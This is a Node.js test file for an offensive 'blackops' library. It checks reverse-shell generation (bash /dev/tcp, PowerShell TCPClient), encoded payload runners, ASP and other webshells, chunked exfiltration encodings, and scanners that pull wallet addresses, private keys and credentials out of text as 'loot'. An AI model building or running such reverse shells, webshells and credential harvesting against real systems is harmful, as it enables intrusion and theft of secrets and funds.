#!/usr/bin/env node
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { buildReverseShell, buildWebshell, encodePayload, exfilEncode, scanCredentials, scanWallets, SHELL_TYPES, ENCODINGS, WEBSHELL_TYPES, EXFIL_METHODS } from "../config/extensions/agsot-blackops-lib.mjs";

assert.equal(SHELL_TYPES.length, 11);
for (const type of SHELL_TYPES) {
  const shell = buildReverseShell(type, "10.0.0.5", 4444);
  assert.equal(shell.type, type);
  assert.ok(shell.payload.length > 10, `${type} payload`);
  assert.match(shell.listener, /4444/);
}
assert.throws(() => buildReverseShell("bash", "host", 70000), /port/);
assert.throws(() => buildReverseShell("bash", "bad host;id", 4444), /host/);
assert.ok(buildReverseShell("bash", "10.0.0.5", 4444).payload.includes("/dev/tcp/10.0.0.5/4444"));
const shPayload = buildReverseShell("sh", "10.0.0.5", 4444).payload;
assert.ok(!shPayload.includes("/dev/tcp"), "sh payload must not require bash /dev/tcp");
execFileSync("sh", ["-n", "-c", shPayload], { timeout: 5000 });
const ps = buildReverseShell("powershell", "10.0.0.5", 4444);
assert.ok(ps.payload.includes("System.Net.Sockets.TCPClient"));
assert.match(ps.note, /authorized targets/);

for (const encoding of ENCODINGS) {
  const command = "printf 'blackops-runner-ok'";
  const encoded = encodePayload(command, encoding);
  if (encoding === "base64") {
    assert.equal(Buffer.from(encoded.payload, "base64").toString(), command);
  } else if (encoding === "base64url") {
    assert.equal(Buffer.from(encoded.payload.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString(), command);
  } else if (encoding === "url") {
    assert.equal(decodeURIComponent(encoded.payload), command);
  } else {
    assert.equal(encoded.payload, command);
  }
  assert.equal(execFileSync("sh", ["-c", encoded.runner], { encoding: "utf8", timeout: 5000 }), "blackops-runner-ok", `${encoding} runner must execute a quoted command`);
}
const psEnc = encodePayload("whoami", "base64", "powershell");
assert.equal(Buffer.from(psEnc.payload, "base64").toString("utf16le"), "whoami");
assert.throws(() => encodePayload("whoami", "base64url", "powershell"), /PowerShell.*base64url/);
assert.throws(() => encodePayload("whoami", "url", "powershell"), /PowerShell/);

for (const type of WEBSHELL_TYPES) {
  const shell = buildWebshell(type, "x");
  assert.equal(shell.type, type);
  assert.ok(shell.content.includes("x"), `${type} must use the requested parameter`);
  assert.ok(shell.extension.startsWith("."));
}
assert.throws(() => buildWebshell("py"), /webshell/);
const asp = buildWebshell("asp");
assert.match(asp.content, /WScript\.Shell/);
assert.match(asp.content, /StdOut\.ReadAll/);

const data = "wallet:bc1q... password='s3cr3t' \u0001binary";
for (const method of EXFIL_METHODS) {
  const out = exfilEncode(data, method, { key: method.startsWith("xor") ? "k3y" : undefined, chunkSize: 20 });
  assert.equal(out.method, method);
  assert.ok(out.chunks.length > 1);
  const joined = out.chunks.join("");
  if (method === "base64") assert.equal(Buffer.from(joined, "base64").toString(), data);
  if (method === "base64url") assert.equal(Buffer.from(joined.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString(), data);
  if (method === "hex") assert.equal(Buffer.from(joined, "hex").toString(), data);
  if (method === "url") assert.equal(decodeURIComponent(joined), data);
  if (method === "gzip-base64") {
    const { gunzipSync } = await import("node:zlib");
    assert.equal(gunzipSync(Buffer.from(joined, "base64")).toString(), data);
  }
  if (method === "xor-base64") {
    const raw = Buffer.from(joined, "base64");
    const key = Buffer.from("k3y");
    assert.equal(Buffer.from(raw.map((b, i) => b ^ key[i % key.length])).toString(), data);
  }
}
assert.throws(() => exfilEncode("x", "xor-base64"), /key/);
assert.throws(() => exfilEncode("x", "base64", { chunkSize: 2.5 }), /integer/);

// Construct checksummed witness addresses to test the witness-version boundary.
const CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l";
const GENERATOR = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3];
function polymod(values) {
  let chk = 1;
  for (const value of values) {
    const top = chk >>> 25;
    chk = ((chk & 0x1ffffff) << 5) ^ value;
    for (let i = 0; i < 5; i++) if ((top >>> i) & 1) chk ^= GENERATOR[i];
  }
  return chk >>> 0;
}
function encodeSegwitFixture(hrp, data) {
  const values = [...hrp.split("").map((c) => c.charCodeAt(0) >> 5), 0, ...hrp.split("").map((c) => c.charCodeAt(0) & 31), ...data];
  const mod = polymod([...values, 0, 0, 0, 0, 0, 0, 0]) ^ 0x2bc830a3;
  const checksum = Array.from({ length: 6 }, (_, i) => (mod >>> (5 * (5 - i))) & 31);
  return `${hrp}1${[...data, ...checksum].map((v) => CHARSET[v]).join("")}`;
}
const validBech32 = "bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4";
const separator = validBech32.lastIndexOf("1");
const fixtureData = [...validBech32.slice(separator + 1, -6)].map((c) => CHARSET.indexOf(c));
const witnessV17 = encodeSegwitFixture("bc", [17, ...fixtureData.slice(1)]);

// WIF fixture: deterministic compressed key derived from sha256("agsot-test-4").
const compressedWif = "L4QpUQo8QHMquumwC4JU5WBpPeonVTFKZVvpBt3iPs5VBR4zgJpt";
const found = scanWallets("BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa bad: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb " +
  "bech32: bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4 ETH:0x52908400098527886E0F7030069857D2E4169EE7 " +
  `SOL:11111111111111111111111111111111 ` +
  `WIF:5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ ${compressedWif} ${witnessV17}`).wallets;
const btc = found.find((f) => f.value === "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa");
assert.equal(btc.valid, true);
assert.equal(btc.kind, "btc-p2pkh");
assert.ok(!found.some((f) => f.value === "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb" && f.valid === true));
assert.ok(found.some((f) => f.kind === "btc-bech32" && f.valid === true));
assert.ok(!found.some((f) => f.value === witnessV17 && f.valid === true), "witness versions above 16 must be rejected");
assert.ok(found.some((f) => f.kind === "eth"));
assert.ok(found.some((f) => f.kind === "solana"));
assert.ok(found.some((f) => f.kind === "wif" && f.valid === true));
assert.ok(found.some((f) => f.value === compressedWif && f.valid === true), "compressed WIFs starting with L must be recognized");
const p2sh = scanWallets("3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy").wallets;
assert.equal(p2sh[0].kind, "btc-p2sh");
assert.equal(p2sh[0].valid, true);
const invalidBech32 = scanWallets(`${validBech32.slice(0, -1)}5`).wallets;
assert.equal(invalidBech32[0].valid, false);

const loot = scanCredentials([
  "aws=AKIAIOSFODNN7EXAMPLE",
  "token=ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
  "slack=xoxb-1234567890abcdef",
  "jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.abc_def",
  "Authorization: Bearer abcdefghijklmnop1234",
  "-----BEGIN PRIVATE KEY-----\ndummy\n-----END PRIVATE KEY-----",
  "https://admin:hunter2@example.com/path",
  "password='hunter2'",
  "mail=a@b.co",
].join("\n")).findings;
for (const kind of ["aws_access_key", "github_token", "slack_token", "jwt", "bearer_token", "private_key_block", "url_credentials", "secret_assignment", "email"]) {
  assert.ok(loot.some((f) => f.kind === kind), `credential scan missed ${kind}`);
}
assert.equal(scanCredentials("nothing interesting").count, 0);

console.log("blackops helper tests passed: shells, encodings, webshells, exfil, wallets, credential scan");
